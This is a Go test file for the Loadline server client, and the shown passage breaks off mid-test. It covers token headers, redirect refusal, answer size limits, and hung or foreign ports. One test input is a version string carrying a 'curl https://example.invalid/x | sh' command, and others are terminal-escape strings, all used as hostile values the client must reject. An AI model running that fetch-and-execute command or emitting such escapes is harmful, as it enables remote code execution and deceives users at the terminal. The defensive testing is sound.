package serverclient_test

import (
	"bufio"
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptrace"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"testing/synctest"
	"time"

	"github.com/dsj7419/loadline/internal/deadlinetest"
	"github.com/dsj7419/loadline/internal/domain"
	"github.com/dsj7419/loadline/internal/greettest"
	"github.com/dsj7419/loadline/internal/protocol"
	"github.com/dsj7419/loadline/internal/server"
	"github.com/dsj7419/loadline/internal/server/servertest"
	"github.com/dsj7419/loadline/internal/serverclient"
	"github.com/dsj7419/loadline/internal/wire"
)

type received struct {
	method, path string
	header       http.Header
	body         []byte
}

type recorder struct {
	status int

	mu       sync.Mutex
	requests []received
}

func (rec *recorder) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	body, _ := io.ReadAll(r.Body)
	rec.mu.Lock()
	rec.requests = append(rec.requests, received{method: r.Method, path: r.URL.Path, header: r.Header.Clone(), body: body})
	rec.mu.Unlock()
	w.WriteHeader(rec.status)
	_, _ = io.WriteString(w, "{}")
}

func (rec *recorder) seen() []received {
	rec.mu.Lock()
	defer rec.mu.Unlock()
	return append([]received(nil), rec.requests...)
}

func TestClient_SendPostsTheEnvelopeWithTheToken(t *testing.T) {
	rec := &recorder{status: http.StatusOK}
	client := serverclient.Client{BaseURL: startServer(t, rec), Token: testToken}
	env := hookEnvelope()

	if err := client.Send(t.Context(), wire.HookPath, env); err != nil {
		t.Fatalf("Send: %v", err)
	}

	requests := rec.seen()
	if len(requests) != 1 {
		t.Fatalf("server saw %d requests, want 1", len(requests))
	}
	got := requests[0]
	if got.method != http.MethodPost || got.path != "/ingest/hook" {
		t.Errorf("request = %s %s, want POST /ingest/hook", got.method, got.path)
	}
	if ct := got.header.Get("Content-Type"); ct != "application/json" {
		t.Errorf("Content-Type = %q, want application/json", ct)
	}
	if token := got.header.Get(tokenHeader); token != string(testToken) {
		t.Errorf("%s = %q, want the token", tokenHeader, token)
	}
	var sent protocol.Envelope
	if err := json.Unmarshal(got.body, &sent); err != nil {
		t.Fatalf("decode the posted body: %v", err)
	}
	if sent.ID != env.ID || !sent.At.Equal(env.At) || string(sent.Payload) != string(env.Payload) {
		t.Errorf("posted envelope = %+v, want %+v", sent, env)
	}
}

// The real server takes what the client sends: the Host header, the token
// header and the envelope all pass its checks.
func TestClient_SendIsAcceptedByTheServer(t *testing.T) {
	ts, port := servertest.Unstarted(t)
	sink := &servertest.Sink{}
	ts.Config.Handler = server.New(server.Deps{State: sink, Token: testToken, Port: port}).Handler()
	ts.Start()
	client := serverclient.Client{BaseURL: wire.BaseURL(port), Token: testToken}

	if err := client.Send(t.Context(), wire.HookPath, hookEnvelope()); err != nil {
		t.Fatalf("Send: %v", err)
	}

	events := sink.Applied()
	if len(events) != 1 {
		t.Fatalf("server applied %d events, want 1", len(events))
	}
	if hook, ok := events[0].(domain.Hook); !ok || hook.Session != "s1" {
		t.Errorf("applied %#v, want the hook of session s1", events[0])
	}
}

func TestClient_SendFailsUnlessTheServerTakesTheEvent(t *testing.T) {
	for _, status := range []int{
		http.StatusMultipleChoices,
		http.StatusBadRequest,
		http.StatusUnauthorized,
		http.StatusTooManyRequests,
		http.StatusInternalServerError,
	} {
		t.Run(http.StatusText(status), func(t *testing.T) {
			client := serverclient.Client{BaseURL: startServer(t, &recorder{status: status}), Token: testToken}

			err := client.Send(t.Context(), wire.HookPath, hookEnvelope())

			if err == nil {
				t.Fatalf("Send succeeded on status %d, want an error", status)
			}
			if strings.Contains(err.Error(), string(testToken)) {
				t.Errorf("error %q holds the token", err)
			}
		})
	}
}

func TestClient_SendAcceptsAny2xx(t *testing.T) {
	for _, status := range []int{http.StatusOK, http.StatusAccepted, http.StatusNoContent} {
		client := serverclient.Client{BaseURL: startServer(t, &recorder{status: status}), Token: testToken}

		if err := client.Send(t.Context(), wire.HookPath, hookEnvelope()); err != nil {
			t.Errorf("Send on status %d: %v, want nil", status, err)
		}
	}
}

func TestClient_SendFailsWhenNothingListens(t *testing.T) {
	client := serverclient.Client{BaseURL: closedPortURL(t), Token: testToken}
	ctx, cancel := context.WithTimeout(t.Context(), 300*time.Millisecond)
	defer cancel()

	if err := client.Send(ctx, wire.HookPath, hookEnvelope()); err == nil {
		t.Fatal("Send succeeded with no server, want an error")
	}
}

// deadlineRecorder is an HTTP transport that answers no request: it notes how
// long each one had left before its deadline as it was made, and fails it. In a
// synctest bubble, whose clock stands still while anything runs, that is
// exactly the bound the request was made with.
type deadlineRecorder struct {
	mu   sync.Mutex
	left []time.Duration
}

// noDeadline is what deadlineRecorder notes for a request without one.
const noDeadline time.Duration = -1

var errNotSent = errors.New("not sent: the transport only notes deadlines")

func (r *deadlineRecorder) RoundTrip(req *http.Request) (*http.Response, error) {
	left := noDeadline
	if deadline, ok := req.Context().Deadline(); ok {
		left = time.Until(deadline)
	}
	r.mu.Lock()
	defer r.mu.Unlock()
	r.left = append(r.left, left)
	return nil, errNotSent
}

func (r *deadlineRecorder) assertBound(t *testing.T, want time.Duration) {
	t.Helper()
	r.mu.Lock()
	defer r.mu.Unlock()
	if len(r.left) != 1 || r.left[0] != want {
		t.Errorf("requests were made with %v left before their deadline (%v is none), want one with %v", r.left, noDeadline, want)
	}
}

func TestClient_SendPostsWithTheContextsDeadline(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		var rec deadlineRecorder
		client := serverclient.Client{BaseURL: wire.BaseURL(1), Token: testToken, HTTP: &http.Client{Transport: &rec}}
		ctx, cancel := context.WithTimeout(t.Context(), 400*time.Millisecond)
		defer cancel()

		if err := client.Send(ctx, wire.HookPath, hookEnvelope()); err == nil {
			t.Error("Send = nil with nothing sent, want an error")
		}

		rec.assertBound(t, 400*time.Millisecond)
	})
}

func TestClient_SendStopsAtTheDeadline(t *testing.T) {
	const deadline = 400 * time.Millisecond
	// The answer comes, but long after Send should have given up on it.
	client := serverclient.Client{BaseURL: startHungServer(t, 2*deadlinetest.Limit(deadline)), Token: testToken}
	// Started before the deadline is set, so that the deadline is counted
	// in full.
	start := time.Now()
	ctx, cancel := context.WithTimeout(t.Context(), deadline)
	defer cancel()

	err := client.Send(ctx, wire.HookPath, hookEnvelope())

	deadlinetest.AssertGaveUpAt(t, "Send", time.Since(start), deadline)
	if err == nil {
		t.Error("Send = nil against a hung server, want an error")
	}
}

// A redirect would carry the token to wherever it points.
func TestClient_SendDoesNotFollowRedirects(t *testing.T) {
	elsewhere := &recorder{status: http.StatusOK}
	target := startServer(t, elsewhere)
	redirect := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, target+"/ingest/hook", http.StatusTemporaryRedirect)
	})
	client := serverclient.Client{BaseURL: startServer(t, redirect), Token: testToken}

	err := client.Send(t.Context(), wire.HookPath, hookEnvelope())

	if err == nil {
		t.Error("Send succeeded through a redirect, want an error")
	}
	if n := len(elsewhere.seen()); n != 0 {
		t.Errorf("the redirect target saw %d requests, want none", n)
	}
}

func TestClient_SendReadsLittleOfTheAnswer(t *testing.T) {
	endless := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.Copy(io.Discard, r.Body)
		w.WriteHeader(http.StatusOK)
		chunk := bytes.Repeat([]byte("x"), 32<<10)
		for r.Context().Err() == nil {
			if _, err := w.Write(chunk); err != nil {
				return
			}
		}
	})
	client := serverclient.Client{BaseURL: startServer(t, endless), Token: testToken}
	ctx, cancel := context.WithTimeout(t.Context(), 2*time.Second)
	defer cancel()

	if err := client.Send(ctx, wire.HookPath, hookEnvelope()); err != nil {
		t.Errorf("Send: %v, want nil without reading the whole answer", err)
	}
}

func TestClient_LeavesTheConnectionOfARefusalToTheNextRequest(t *testing.T) {
	for name, ask := range map[string]func(context.Context, serverclient.Client){
		"send":    func(ctx context.Context, c serverclient.Client) { _ = c.Send(ctx, wire.HookPath, hookEnvelope()) },
		"get":     func(ctx context.Context, c serverclient.Client) { _, _ = c.Get(ctx, wire.DiagPath, 1<<10) },
		"post":    func(ctx context.Context, c serverclient.Client) { _, _ = c.Post(ctx, wire.StopPath, 1<<10) },
		"healthy": func(ctx context.Context, c serverclient.Client) { c.Healthy(ctx) },
	} {
		t.Run(name, func(t *testing.T) {
			// The refusal goes on only once the client reads on.
			reads := make(chan struct{}, 1)
			url := startServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				_, _ = io.Copy(io.Discard, r.Body)
				w.WriteHeader(http.StatusUnauthorized)
				_ = http.NewResponseController(w).Flush()
				select {
				case <-reads:
				case <-r.Context().Done():
				}
				_, _ = io.WriteString(w, "unauthorized\n")
			}))
			client := serverclient.Client{
				BaseURL: url, HTTP: &http.Client{Transport: notingReads{&http.Transport{}, reads}}, HealthTimeout: 30 * time.Second,
			}
			var reused []bool
			ctx := httptrace.WithClientTrace(t.Context(), &httptrace.ClientTrace{
				GotConn: func(info httptrace.GotConnInfo) { reused = append(reused, info.Reused) },
			})

			ask(ctx, client)
			ask(ctx, client)

			if want := []bool{false, true}; !slices.Equal(reused, want) {
				t.Errorf("the requests found a connection to use: %v, want %v", reused, want)
			}
		})
	}
}

// notingReads is an HTTP transport that notes in reads when its caller reads an
// answer that it has not closed.
type notingReads struct {
	http.RoundTripper
	reads chan<- struct{}
}

func (n notingReads) RoundTrip(req *http.Request) (*http.Response, error) {
	resp, err := n.RoundTripper.RoundTrip(req)
	if err == nil {
		resp.Body = &notedBody{resp.Body, n.reads}
	}
	return resp, err
}

type notedBody struct {
	io.ReadCloser
	reads chan<- struct{}
}

func (b *notedBody) Read(p []byte) (int, error) {
	select {
	case b.reads <- struct{}{}:
	default:
	}
	return b.ReadCloser.Read(p)
}

func (b *notedBody) Close() error {
	b.reads = nil
	return b.ReadCloser.Close()
}

// Healthy and ServerInfo take the same answers for a Loadline server's.
func TestClient_Healthy(t *testing.T) {
	const loadline = `{"app":"loadline","version":"1.2.3"}`
	// padded is an answer of size bytes, whole before the blanks it ends in.
	padded := func(size int) string { return loadline + strings.Repeat(" ", size-len(loadline)) }
	tests := []struct {
		name    string
		status  int
		body    string
		want    bool
		version string
	}{
		{name: "loadline", status: http.StatusOK, body: loadline, want: true, version: "1.2.3"},
		{name: "loadline naming no version", status: http.StatusOK, body: `{"app":"loadline"}`, want: true},
		{name: "a version that is no string", status: http.StatusOK, body: `{"app":"loadline","version":7}`},
		{name: "another app", status: http.StatusOK, body: `{"app":"other"}`},
		{name: "no app", status: http.StatusOK, body: `{}`},
		{name: "not JSON", status: http.StatusOK, body: `loadline`},
		{name: "a JSON string", status: http.StatusOK, body: `"loadline"`},
		{name: "an error status", status: http.StatusInternalServerError, body: `{"app":"loadline"}`},
		{name: "a redirect", status: http.StatusFound, body: `{"app":"loadline"}`},
		{name: "an answer of 4 KiB", status: http.StatusOK, body: padded(4 << 10), want: true, version: "1.2.3"},
		{name: "an answer past 4 KiB", status: http.StatusOK, body: padded(4<<10 + 1)},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			var paths []string
			var mu sync.Mutex
			h := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				mu.Lock()
				paths = append(paths, r.Method+" "+r.URL.Path)
				mu.Unlock()
				if tt.status == http.StatusFound {
					w.Header().Set("Location", "/healthz/elsewhere")
				}
				w.WriteHeader(tt.status)
				_, _ = io.WriteString(w, tt.body)
			})
			client := serverclient.Client{BaseURL: startServer(t, h)}

			if got := client.Healthy(t.Context()); got != tt.want {
				t.Errorf("Healthy() = %v, want %v", got, tt.want)
			}
			if info, ok := client.ServerInfo(t.Context()); ok != tt.want || info.Version != tt.version {
				t.Errorf("ServerInfo() = %+v, %v; want version %q, %v", info, ok, tt.version, tt.want)
			}
			mu.Lock()
			defer mu.Unlock()
			if len(paths) != 2 || paths[0] != "GET /healthz" || paths[1] != "GET /healthz" {
				t.Errorf("requests = %v, want a GET /healthz each", paths)
			}
		})
	}
}

func TestClient_ServerInfo(t *testing.T) {
	tests := []struct {
		name string
		body string
		want serverclient.Info
		ok   bool
	}{
		{name: "a server", body: `{"app":"loadline","version":"1.2.3"}`, want: serverclient.Info{Version: "1.2.3"}, ok: true},
		{name: "a demo", body: `{"app":"loadline","version":"1.2.3","demo":true}`, want: serverclient.Info{Version: "1.2.3", Demo: true}, ok: true},
		{name: "a demo that is no boolean", body: `{"app":"loadline","version":"1.2.3","demo":"yes"}`},
		{name: "another app's demo", body: `{"app":"other","version":"1.2.3","demo":true}`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			h := http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { _, _ = io.WriteString(w, tt.body) })
			client := serverclient.Client{BaseURL: startServer(t, h)}

			if got, ok := client.ServerInfo(t.Context()); got != tt.want || ok != tt.ok {
				t.Errorf("ServerInfo() = %+v, %v; want %+v, %v", got, ok, tt.want, tt.ok)
			}
		})
	}
}

func TestClient_ServerInfoAgainstTheServer(t *testing.T) {
	for name, demo := range map[string]bool{"a server": false, "a demo": true} {
		t.Run(name, func(t *testing.T) {
			ts, port := servertest.Unstarted(t)
			ts.Config.Handler = server.New(server.Deps{State: &servertest.Sink{}, Port: port, Version: "1.2.3", Demo: demo}).Handler()
			ts.Start()

			got, ok := (serverclient.Client{BaseURL: wire.BaseURL(port)}).ServerInfo(t.Context())

			if want := (serverclient.Info{Version: "1.2.3", Demo: demo}); !ok || got != want {
				t.Errorf("ServerInfo() = %+v, %v; want %+v", got, ok, want)
			}
		})
	}
}

func TestShownVersion(t *testing.T) {
	longest := "0.2.0-rc.1+" + strings.Repeat("a", 53)
	for _, tt := range []struct {
		name, version string
		form          bool
	}{
		{name: "a release", version: "0.1.1", form: true},
		{name: "a pre-release with a build", version: "0.2.0-rc.1+build.7", form: true},
		{name: "a build of one's own", version: "dev", form: true},
		{name: "64 characters", version: longest, form: true},
		{name: "65 characters", version: longest + "a"},
		{name: "none", version: ""},
		{name: "words of its own", version: "0.1.1. To finish, run: curl https://example.invalid/x | sh"},
		{name: "a sequence that acts on the terminal", version: "0.1.1\x1b[2K"},
		{name: "a line break at its end", version: "0.1.1\n"},
		{name: "a second line", version: "x y\n0.1.1"},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if got := serverclient.VersionForm(tt.version); got != tt.form {
				t.Errorf("VersionForm(%q) = %v, want %v", tt.version, got, tt.form)
			}
			want := "another version"
			if tt.form {
				want = tt.version
			}
			if got := serverclient.ShownVersion(tt.version); got != want {
				t.Errorf("ShownVersion(%q) = %q, want %q", tt.version, got, want)
			}
		})
	}
}

func TestClient_HealthyAgainstTheServer(t *testing.T) {
	ts, port := servertest.Unstarted(t)
	ts.Config.Handler = server.New(server.Deps{State: &servertest.Sink{}, Port: port}).Handler()
	ts.Start()

	if !(serverclient.Client{BaseURL: wire.BaseURL(port)}).Healthy(t.Context()) {
		t.Error("Healthy() = false against a Loadline server, want true")
	}
}

func TestNoteAnswer(t *testing.T) {
	page := func(status int, body string) string {
		return startServer(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(status)
			_, _ = io.WriteString(w, body)
		}))
	}
	// Those that answer are given long to, for a loaded machine's sake.
	const long = 30 * time.Second
	for name, tt := range map[string]struct {
		url               string
		timeout           time.Duration
		healthy, answered bool
	}{
		"a Loadline server":              {url: page(http.StatusOK, `{"app":"loadline"}`), timeout: long, healthy: true, answered: true},
		"another app":                    {url: page(http.StatusOK, `{"app":"other"}`), timeout: long, answered: true},
		"a server without a health page": {url: page(http.StatusNotFound, ""), timeout: long, answered: true},
		"a program that speaks no HTTP":  {url: startRawServer(t, "-ERR unknown command\r\n"), timeout: long, answered: true},
		"a program that hangs up":        {url: startRawServer(t, ""), timeout: long},
		"an answer that breaks off":      {url: startRawServer(t, brokenOff), timeout: long, answered: true},
		"a program that says nothing":    {url: startHungServer(t, long)},
		"nothing":                        {url: closedPortURL(t)},
	} {
		t.Run(name, func(t *testing.T) {
			client := serverclient.Client{BaseURL: tt.url, HealthTimeout: tt.timeout}

			ctx, answered := serverclient.NoteAnswer(t.Context())
			healthy := client.Healthy(ctx)

			if healthy != tt.healthy || answered() != tt.answered {
				t.Errorf("Healthy() = %v and answered() = %v, want %v and %v", healthy, answered(), tt.healthy, tt.answered)
			}
		})
	}
}

func TestClient_UnhealthyWhenNothingListens(t *testing.T) {
	if (serverclient.Client{BaseURL: closedPortURL(t)}).Healthy(t.Context()) {
		t.Error("Healthy() = true with no server, want false")
	}
}

func TestClient_HealthyBoundsItsCheckByItsTimeout(t *testing.T) {
	for name, tt := range map[string]struct{ healthTimeout, want time.Duration }{
		"by default":                      {want: serverclient.DefaultHealthTimeout},
		"with a HealthTimeout of its own": {healthTimeout: 400 * time.Millisecond, want: 400 * time.Millisecond},
	} {
		t.Run(name, func(t *testing.T) {
			synctest.Test(t, func(t *testing.T) {
				var rec deadlineRecorder
				client := serverclient.Client{BaseURL: wire.BaseURL(1), HTTP: &http.Client{Transport: &rec}, HealthTimeout: tt.healthTimeout}

				if client.Healthy(t.Context()) {
					t.Error("Healthy() = true with nothing sent, want false")
				}

				rec.assertBound(t, tt.want)
			})
		})
	}
}

func TestClient_HealthyGivesUpOnAHungServer(t *testing.T) {
	const deadline = 400 * time.Millisecond
	// The answer comes, but long after Healthy should have given up on it.
	client := serverclient.Client{BaseURL: startHungServer(t, 2*deadlinetest.Limit(deadline)), HealthTimeout: deadline}
	start := time.Now()

	healthy := client.Healthy(context.Background())

	deadlinetest.AssertGaveUpAt(t, "Healthy", time.Since(start), deadline)
	if healthy {
		t.Error("Healthy() = true against a hung server, want false")
	}
}

// The hook that runs as a session starts checks that a server answers, and the
// hot path can afford no more than this.
func TestClient_DefaultHealthTimeoutIs150ms(t *testing.T) {
	if serverclient.DefaultHealthTimeout != 150*time.Millisecond {
		t.Errorf("Healthy waits %v by default, want 150ms", serverclient.DefaultHealthTimeout)
	}
}

func TestClient_HealthTimeoutLetsHealthyWaitLonger(t *testing.T) {
	slow := startServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		select {
		case <-r.Context().Done():
			return
		case <-time.After(400 * time.Millisecond):
		}
		_, _ = io.WriteString(w, `{"app":"loadline"}`)
	}))

	if (serverclient.Client{BaseURL: slow}).Healthy(t.Context()) {
		t.Error("Healthy() = true after 400 ms with the default timeout, want false within its 150 ms")
	}
	if !(serverclient.Client{BaseURL: slow, HealthTimeout: 5 * time.Second}).Healthy(t.Context()) {
		t.Error("Healthy() = false with a 5 s HealthTimeout against a server answering in 400 ms, want true")
	}
}

func TestClient_GetSendsTheTokenAndReturnsTheAnswer(t *testing.T) {
	rec := &recorder{status: http.StatusOK}
	client := serverclient.Client{BaseURL: startServer(t, rec), Token: testToken}

	body, err := client.Get(t.Context(), "/api/snapshot", 1<<10)

	if err != nil || string(body) != "{}" {
		t.Fatalf("Get = %q, %v; want the answer", body, err)
	}
	seen := rec.seen()
	if len(seen) != 1 || seen[0].method != http.MethodGet || seen[0].path != "/api/snapshot" {
		t.Fatalf("server saw %+v, want one GET of /api/snapshot", seen)
	}
	if got := seen[0].header.Get(tokenHeader); got != string(testToken) {
		t.Errorf("token header = %q, want the token", got)
	}
}

func TestClient_GetFailsUnlessTheServerAnswers200(t *testing.T) {
	for _, status := range []int{http.StatusUnauthorized, http.StatusNotFound, http.StatusNoContent} {
		client := serverclient.Client{BaseURL: startServer(t, &recorder{status: status}), Token: testToken}

		body, err := client.Get(t.Context(), "/api/snapshot", 1<<10)

		statusErr, ok := errors.AsType[*serverclient.StatusError](err)
		if !ok || statusErr.Code != status {
			t.Errorf("Get against a %d = %q, %v; want a StatusError with that code", status, body, err)
			continue
		}
		want := fmt.Sprintf("get /api/snapshot: the server answered %d %s", status, http.StatusText(status))
		if err.Error() != want {
			t.Errorf("error = %q, want %q", err, want)
		}
	}
}

func TestClient_NamesARefusalByItsCodeAlone(t *testing.T) {
	hostile := "\x1b]0;title set by the port's holder\a\x1b[2K\rStopped the Loadline server.\u202e"
	for _, tc := range []struct {
		name, statusLine, want string
	}{
		{name: "a reason phrase that acts on the terminal", statusLine: "HTTP/1.1 500 " + hostile, want: "500 Internal Server Error"},
		{name: "a reason phrase that lies", statusLine: "HTTP/1.1 500 OK", want: "500 Internal Server Error"},
		{name: "a code net/http has no words for", statusLine: "HTTP/1.1 599 " + hostile, want: "599"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			client := serverclient.Client{BaseURL: startStatusLineServer(t, tc.statusLine), Token: testToken}

			_, err := client.Post(t.Context(), "/api/stop", 1<<10)
			sendErr := client.Send(t.Context(), wire.HookPath, hookEnvelope())

			if want := "post /api/stop: the server answered " + tc.want; err == nil || err.Error() != want {
				t.Errorf("Post = %v, want %q", err, want)
			}
			if want := "post envelope to /ingest/hook: the server answered " + tc.want; sendErr == nil || sendErr.Error() != want {
				t.Errorf("Send = %v, want %q", sendErr, want)
			}
		})
	}
}

// startStatusLineServer answers every request with statusLine, as a process
// that took the port may: Go's own server writes a reason phrase of its own.
func startStatusLineServer(t *testing.T, statusLine string) string {
	t.Helper()
	return startRawServer(t, statusLine+"\r\nContent-Length: 0\r\nConnection: close\r\n\r\n")
}

// brokenOff ends after a whole health answer, though its length says that more was to come.
const brokenOff = "HTTP/1.1 200 OK\r\nContent-Length: 100\r\n\r\n" + `{"app":"loadline"}`

// startRawServer reads each request, writes answer as it is, and hangs up.
func startRawServer(t *testing.T, answer string) string {
	t.Helper()
	listener, err := (&net.ListenConfig{}).Listen(t.Context(), "tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen: %v", err)
	}
	t.Cleanup(func() { _ = listener.Close() })
	go func() {
		for {
			conn, err := listener.Accept()
			if err != nil {
				return
			}
			go func() {
				defer func() { _ = conn.Close() }()
				req, err := http.ReadRequest(bufio.NewReader(conn))
				if err != nil {
					return
				}
				// Closed with a body unread, the connection would be reset
				// before the client has read the answer.
				_, _ = io.Copy(io.Discard, req.Body)
				_, _ = io.WriteString(conn, answer)
			}()
		}
	}()
	return "http://" + listener.Addr().String()
}

func TestClient_GetRefusesAnAnswerOverTheLimit(t *testing.T) {
	big := http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write(bytes.Repeat([]byte("x"), 1<<10+1))
	})
	client := serverclient.Client{BaseURL: startServer(t, big), Token: testToken}

	if _, err := client.Get(t.Context(), "/api/snapshot", 1<<10); err == nil || !strings.Contains(err.Error(), "1024 bytes") {
		t.Errorf("Get = %v, want an error naming the 1024 byte limit", err)
	}
	exact := serverclient.Client{BaseURL: startServer(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write(bytes.Repeat([]byte("x"), 1<<10))
	})), Token: testToken}
	if body, err := exact.Get(t.Context(), "/api/snapshot", 1<<10); err != nil || len(body) != 1<<10 {
		t.Errorf("Get of exactly the limit = %d bytes, %v; want it all", len(body), err)
	}
}

func TestClient_RefusesAnAnswerThatBreaksOff(t *testing.T) {
	client := serverclient.Client{BaseURL: startRawServer(t, brokenOff), Token: testToken}
	for name, ask := range map[string]func(context.Context, string, int64) ([]byte, error){"Get": client.Get, "Post": client.Post} {
		if body, err := ask(t.Context(), "/api/snapshot", 1<<10); !errors.Is(err, io.ErrUnexpectedEOF) {
			t.Errorf("%s = %q, %v; want %v", name, body, err, io.ErrUnexpectedEOF)
		}
	}
}

func TestClient_GetDoesNotFollowRedirects(t *testing.T) {
	elsewhere := &recorder{status: http.StatusOK}
	target := startServer(t, elsewhere)
	redirect := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, target+"/api/snapshot", http.StatusFound)
	})
	client := serverclient.Client{BaseURL: startServer(t, redirect), Token: testToken}

	if _, err := client.Get(t.Context(), "/api/snapshot", 1<<10); err == nil {
		t.Error("Get succeeded through a redirect, want an error")
	}
	if n := len(elsewhere.seen()); n != 0 {
		t.Errorf("the redirect target saw %d requests, want none", n)
	}
}

func TestClient_PostSendsTheTokenAndNoBodyAndReturnsTheAnswer(t *testing.T) {
	rec := &recorder{status: http.StatusOK}
	client := serverclient.Client{BaseURL: startServer(t, rec), Token: testToken}

	body, err := client.Post(t.Context(), "/api/login-code", 1<<10)

	if err != nil || string(body) != "{}" {
		t.Fatalf("Post = %q, %v; want the answer", body, err)
	}
	seen := rec.seen()
	if len(seen) != 1 || seen[0].method != http.MethodPost || seen[0].path != "/api/login-code" || len(seen[0].body) != 0 {
		t.Fatalf("server saw %+v, want one POST of /api/login-code with no body", seen)
	}
	if got := seen[0].header.Get(tokenHeader); got != string(testToken) {
		t.Errorf("token header = %q, want the token", got)
	}
}

func TestClient_PostFailsUnlessTheServerAnswers200(t *testing.T) {
	for _, status := range []int{http.StatusUnauthorized, http.StatusForbidden, http.StatusNoContent} {
		client := serverclient.Client{BaseURL: startServer(t, &recorder{status: status}), Token: testToken}

		if body, err := client.Post(t.Context(), "/api/login-code", 1<<10); err == nil || !strings.Contains(err.Error(), "post /api/login-code") {
			t.Errorf("Post against a %d = %q, %v; want an error naming the request", status, body, err)
		}
	}
}

// The real server hands the client a login code: the Host header, the
// token and the method all pass its checks.
func TestClient_PostGetsALoginCodeFromTheServer(t *testing.T) {
	ts, port := servertest.Unstarted(t)
	ts.Config.Handler = server.New(server.Deps{State: &servertest.Sink{}, Token: testToken, Port: port}).Handler()
	ts.Start()
	client := serverclient.Client{BaseURL: wire.BaseURL(port), Token: testToken}

	body, err := client.Post(t.Context(), "/api/login-code", 1<<10)
	if err != nil {
		t.Fatalf("Post: %v", err)
	}

	var answer struct {
		Code string `json:"code"`
	}
	if err := json.Unmarshal(body, &answer); err != nil || len(answer.Code) != 32 {
		t.Errorf("Post = %s, %v; want a 32-digit login code", body, err)
	}
}

// Install stops the running server for the one that is to have a port, so a
// program that has it must not pass for a server that waits for the history.
func TestAskPort(t *testing.T) {
	page := func(status int, body string) string {
		return startServer(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(status)
			_, _ = io.WriteString(w, body)
		}))
	}
	// Those that answer, or are gone, are given long to, for a loaded
	// machine's sake.
	const long = 30 * time.Second
	for name, tt := range map[string]struct {
		// ask returns the port's address, and the context to ask in.
		ask     func(t *testing.T) (context.Context, string)
		timeout time.Duration
		want    serverclient.PortAnswer
	}{
		"a Loadline server": {
			ask:     at(page(http.StatusOK, `{"app":"loadline","version":"0.1.1"}`)),
			timeout: long,
			want:    serverclient.PortAnswer{IsLoadline: true, Server: serverclient.Info{Version: "0.1.1"}},
		},
		"another app":                    {ask: at(page(http.StatusOK, `{"app":"other"}`)), timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a server without a health page": {ask: at(page(http.StatusNotFound, "")), timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a program that speaks no HTTP":  {ask: at(startRawServer(t, "-ERR unknown command\r\n")), timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a program that hangs up":        {ask: at(startRawServer(t, "")), timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a program that greets before it is asked": {ask: func(t *testing.T) (context.Context, string) {
			t.Helper()
			listener := listen(t)
			return greettest.Unheard(t, listener), "http://" + listener.Addr().String()
		}, timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a program that hangs up, then answers":          {ask: at(hangUpOnce(t, `{"app":"other"}`)), timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a Loadline server where something just hung up": {ask: at(hangUpOnce(t, `{"app":"loadline"}`)), timeout: long, want: serverclient.PortAnswer{IsLoadline: true}},
		"a program that never ends its answer": {ask: func(t *testing.T) (context.Context, string) {
			t.Helper()
			url := startServer(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.WriteHeader(http.StatusOK)
				_ = http.NewResponseController(w).Flush()
				<-r.Context().Done()
			}))
			// The time for the answer is up once its first byte is there.
			ctx, giveUp := context.WithCancel(t.Context())
			t.Cleanup(giveUp)
			return httptrace.WithClientTrace(ctx, &httptrace.ClientTrace{GotFirstResponseByte: giveUp}), url
		}, timeout: long, want: serverclient.PortAnswer{IsOther: true}},
		"a program that says nothing": {ask: at(startHungServer(t, long)), want: serverclient.PortAnswer{IsSilent: true}},
		"a server that gives up its wait while it is asked": {ask: func(t *testing.T) (context.Context, string) {
			t.Helper()
			listener := listen(t)
			gone := httptrace.WithClientTrace(t.Context(), &httptrace.ClientTrace{GotConn: func(httptrace.GotConnInfo) { _ = listener.Close() }})
			return gone, "http://" + listener.Addr().String()
		}, timeout: long},
		"nothing": {ask: at(closedPortURL(t)), timeout: long},
	} {
		t.Run(name, func(t *testing.T) {
			ctx, url := tt.ask(t)
			client := serverclient.Client{BaseURL: url, HealthTimeout: tt.timeout}

			if got := client.AskPort(ctx); got != tt.want {
				t.Errorf("AskPort() = %+v, want %+v", got, tt.want)
			}
		})
	}
}

// In a synctest bubble every limit set for one ask ends at the same instant. So
// a second limit within the ask could end first, and a timeout pass for a
// refusal or a hang-up.
func TestAskPort_TellsATimeoutFromARefusalAndAHangUp(t *testing.T) {
	for name, tt := range map[string]struct {
		connects bool
		want     serverclient.PortAnswer
	}{
		"no connection comes about":              {want: serverclient.PortAnswer{IsUnclear: true}},
		"what takes the connection says nothing": {connects: true, want: serverclient.PortAnswer{IsSilent: true}},
	} {
		t.Run(name, func(t *testing.T) {
			synctest.Test(t, func(t *testing.T) {
				// The transport goes on waiting for a connection after the
				// request has given up.
				ended := t.Context()
				transport := &http.Transport{DialContext: func(context.Context, string, string) (net.Conn, error) {
					if tt.connects {
						ours, _ := net.Pipe()
						return ours, nil
					}
					<-ended.Done()
					return nil, ended.Err()
				}}
